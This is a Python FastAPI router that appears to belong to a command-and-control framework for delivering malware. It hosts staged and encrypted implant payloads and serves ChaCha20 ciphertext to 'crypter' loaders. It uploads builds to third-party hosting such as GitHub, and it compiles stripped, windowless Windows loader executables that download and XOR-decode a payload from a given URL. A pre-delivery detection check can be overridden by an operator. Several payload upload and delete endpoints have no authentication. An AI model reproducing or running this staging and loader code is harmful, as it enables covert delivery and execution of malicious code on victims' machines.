import os
import subprocess
import tempfile

from fastapi import APIRouter, File, HTTPException, Request, UploadFile
from fastapi.responses import FileResponse, Response
from pydantic import BaseModel

from ..codegen import get_output_dir
from ..state import PAYLOAD_DIR, get_request_user_id

router = APIRouter()


# ---------------------------------------------------------------------------
# Gate-hosted staged payloads
# ---------------------------------------------------------------------------

@router.get("/s/{file_id}", include_in_schema=False)
async def serve_staged(file_id: str):
    from ..staging import staged_files
    file_id = file_id.replace("..", "").replace("/", "")
    path = staged_files.get(file_id)
    if not path or not path.exists():
        return Response(status_code=404)
    return Response(content=path.read_bytes(), media_type="text/plain")


@router.get("/st/{token}", include_in_schema=False)
async def serve_stage(token: str, request: Request, h: int = 0, o: int = -1, l: int = -1):
    """Serve a GS2 stage: header with ?h=1, ciphertext with ?o=&l= or Range."""
    from ..stage_proto import DEFAULT_CHUNK
    from ..staging import stage_bytes, stage_get, stage_header, stage_note_hit

    info = stage_get(token)
    if not info:
        return Response(status_code=404)

    # Pre-delivery detection gate: a blocked stage never leaves the server.
    from ..detgate import stage_blocked
    if stage_blocked(token):
        return Response(status_code=404)

    stage_note_hit(token)

    if h:
        header = stage_header(token)
        if not header:
            return Response(status_code=404)
        return Response(content=header, media_type="application/octet-stream",
                        headers={"Cache-Control": "no-store"})

    offset = o
    length = l
    rng = request.headers.get("range", "")
    if offset < 0 and rng.startswith("bytes="):
        spec = rng[6:].split(",")[0]
        first, _, last = spec.partition("-")
        try:
            offset = int(first or 0)
            length = (int(last) if last else info["total"] - 1) - offset + 1
        except ValueError:
            offset, length = 0, DEFAULT_CHUNK
    if offset < 0:
        offset = 0
    if length <= 0:
        length = int(info.get("chunk") or DEFAULT_CHUNK)
    length = min(length, 1024 * 1024, max(0, info["total"] - offset))

    data = stage_bytes(token, offset, length)
    if data is None:
        return Response(status_code=404)
    headers = {
        "Accept-Ranges": "bytes",
        "Cache-Control": "no-store",
        "Content-Range": f"bytes {offset}-{offset + len(data) - 1}/{info['total']}",
    }
    return Response(content=data, status_code=206,
                    media_type="application/octet-stream", headers=headers)


@router.get("/api/stages")
async def list_stages(request: Request):
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")
    from ..staging import stage_stats
    return stage_stats()


@router.delete("/api/stages/{token}")
async def delete_stage(token: str, request: Request):
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")
    from ..staging import stage_delete
    if not stage_delete(token):
        raise HTTPException(404, "Stage not found")
    return {"deleted": token}


@router.get("/cpld/{token}", include_in_schema=False)
async def serve_crypter_payload(token: str):
    """Serve raw ChaCha20 ciphertext for staged PE crypter loaders."""
    from ..staging import staged_files
    token = token.replace("..", "").replace("/", "")
    file_id = f"c_{token}"
    path = staged_files.get(file_id)
    if not path or not path.exists():
        return Response(status_code=404)
    return Response(content=path.read_bytes(), media_type="application/octet-stream")


# ---------------------------------------------------------------------------
# Staging API — upload binary to hosting + generate loaders
# ---------------------------------------------------------------------------

def _build_binaries(build_dir) -> list:
    """Return the deliverable files of a build directory.

    Windows and Android builds have an extension (.exe/.dll/.apk). Linux and
    macOS builds do not, so the old extension-only filter failed with
    "No binary found in build" for every Linux build.
    """
    skip_stems = {"raw_implant", "unsigned", "loader", "build_config", "build_error"}
    out = []
    for f in build_dir.iterdir():
        if not f.is_file() or f.name.startswith("."):
            continue
        name = f.name.lower()
        if f.stem in skip_stems or "covirt" in f.stem.lower():
            continue
        if f.suffix.lower() in (".exe", ".dll", ".bin", ".apk", ".elf", ".log",
                                ".json", ".c", ".h", ".pem", ".txt", ".py", ".sh"):
            if f.suffix.lower() not in (".exe", ".dll", ".bin", ".apk", ".elf"):
                continue
        out.append(f)
    return out


class ScanRequest(BaseModel):
    build_id: str
    key: str = ""


@router.get("/api/detgate/status")
async def detgate_status(request: Request):
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")
    from .. import detgate
    return detgate.status()


@router.post("/api/detgate/scan")
async def detgate_scan(req: ScanRequest, request: Request):
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")
    from .. import detgate

    build_dir = get_output_dir() / req.build_id
    if not build_dir.exists():
        raise HTTPException(404, "Build not found")
    binaries = _build_binaries(build_dir)
    if not binaries:
        raise HTTPException(404, "No binary found in build")
    binary = sorted(binaries, key=lambda f: f.stat().st_size, reverse=True)[0]

    result = detgate.scan_file(binary)
    result["binary"] = binary.name
    key = req.key or req.build_id
    detgate.record(key, result)
    return result


@router.get("/api/detgate/verdict/{key}")
async def detgate_verdict(key: str, request: Request):
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")
    from .. import detgate
    v = detgate.verdict(key)
    if not v:
        raise HTTPException(404, "No verdict for that key")
    return v


class OverrideRequest(BaseModel):
    key: str
    reason: str


@router.post("/api/detgate/override")
async def detgate_override(req: OverrideRequest, request: Request):
    uid = get_request_user_id(request)
    if not uid:
        raise HTTPException(401, "Not authenticated")
    from .. import detgate
    try:
        detgate.override(req.key, req.reason, who=str(uid))
    except ValueError as exc:
        raise HTTPException(400, str(exc))
    return {"ok": True, "key": req.key, "reason": req.reason.strip()}


class StageRequest(BaseModel):
    build_id: str
    host_method: str = "gate"
    github_token: str = ""
    gate_url: str = ""
    gate_token: str = ""
    split: bool = False
    litterbox_time: str = "24h"


@router.post("/api/stage")
async def stage_build(req: StageRequest, request: Request):
    from ..staging import stage_payload, stage_payload_split

    build_dir = get_output_dir() / req.build_id
    if not build_dir.exists():
        raise HTTPException(404, "Build not found")

    exe_files = _build_binaries(build_dir)
    if not exe_files:
        raise HTTPException(404, "No binary found in build")
    binary = sorted(exe_files, key=lambda f: f.stat().st_size, reverse=True)[0]

    # Detection gate: refuse to stage an artefact that scores BLOCK unless an
    # operator already recorded an override with a reason.
    from .. import detgate
    verdict = detgate.scan_file(binary)
    detgate.record(req.build_id, verdict)
    if detgate.is_blocked(req.build_id):
        raise HTTPException(409, {
            "error": "detection gate blocked this build",
            "build_id": req.build_id,
            "verdict": verdict,
        })

    gate_url = req.gate_url
    if req.host_method == "gate" and not gate_url:
        host = request.headers.get("host", "")
        scheme = "https" if request.url.scheme == "https" else "http"
        gate_url = f"{scheme}://{host}"

    if req.split:
        result = stage_payload_split(
            binary_path=binary,
            host_method=req.host_method,
            github_token=req.github_token,
            gate_url=gate_url,
            litterbox_time=req.litterbox_time,
            gate_token=req.gate_token,
        )
    else:
        result = stage_payload(
            binary_path=binary,
            host_method=req.host_method,
            github_token=req.github_token,
            gate_url=gate_url,
            litterbox_time=req.litterbox_time,
            gate_token=req.gate_token,
        )
    return result


class CompileLoaderRequest(BaseModel):
    url: str
    xor_key_hex: str


@router.post("/api/stage/compile-loader")
async def compile_loader(req: CompileLoaderRequest, request: Request):
    if not get_request_user_id(request):
        raise HTTPException(401, "Not authenticated")

    try:
        xor_key = bytes.fromhex(req.xor_key_hex)
    except ValueError:
        raise HTTPException(400, "Invalid xor_key_hex")

    from ..staging import _gen_c_loader_src
    src = _gen_c_loader_src(req.url, xor_key)

    with tempfile.TemporaryDirectory() as tmpdir:
        src_path = os.path.join(tmpdir, "loader.c")
        out_path = os.path.join(tmpdir, "loader.exe")
        with open(src_path, "w") as f:
            f.write(src)

        result = subprocess.run(
            ["x86_64-w64-mingw32-gcc", src_path, "-o", out_path,
             "-lwinhttp", "-lcrypt32", "-mwindows", "-O2", "-s"],
            capture_output=True, text=True, timeout=60,
        )
        if result.returncode != 0:
            raise HTTPException(500, f"Compile error: {result.stderr[:800]}")

        exe_data = open(out_path, "rb").read()

    return Response(
        content=exe_data,
        media_type="application/octet-stream",
        headers={"Content-Disposition": 'attachment; filename="loader.exe"'},
    )


# ---------------------------------------------------------------------------
# Payload hosting (upload/list/delete)
# ---------------------------------------------------------------------------

@router.get("/payload/{filename}")
async def serve_payload(filename: str):
    from pathlib import Path
    safe = Path(filename).name
    path = (PAYLOAD_DIR / safe).resolve()
    if not path.is_relative_to(PAYLOAD_DIR.resolve()) or not path.exists():
        raise HTTPException(404, "Payload not found")
    return FileResponse(path, filename=safe, media_type="application/octet-stream")


@router.post("/api/payload/upload")
async def upload_payload(file: UploadFile = File(...)):
    from pathlib import Path
    safe = Path(file.filename or "payload.bin").name
    if not safe:
        raise HTTPException(400, "Bad filename")
    dest = PAYLOAD_DIR / safe
    content = await file.read()
    dest.write_bytes(content)
    return {"filename": safe, "size": len(content)}


@router.get("/api/payload/list")
async def list_payloads():
    files = []
    for p in sorted(PAYLOAD_DIR.iterdir(), key=lambda x: x.stat().st_mtime, reverse=True):
        if p.is_file():
            files.append({"filename": p.name, "size": p.stat().st_size,
                          "ts": int(p.stat().st_mtime)})
    return files


@router.delete("/api/payload/{filename}")
async def delete_payload(filename: str):
    from pathlib import Path
    safe = Path(filename).name
    path = (PAYLOAD_DIR / safe).resolve()
    if not path.is_relative_to(PAYLOAD_DIR.resolve()) or not path.exists():
        raise HTTPException(404, "Not found")
    path.unlink()
    return {"deleted": safe}
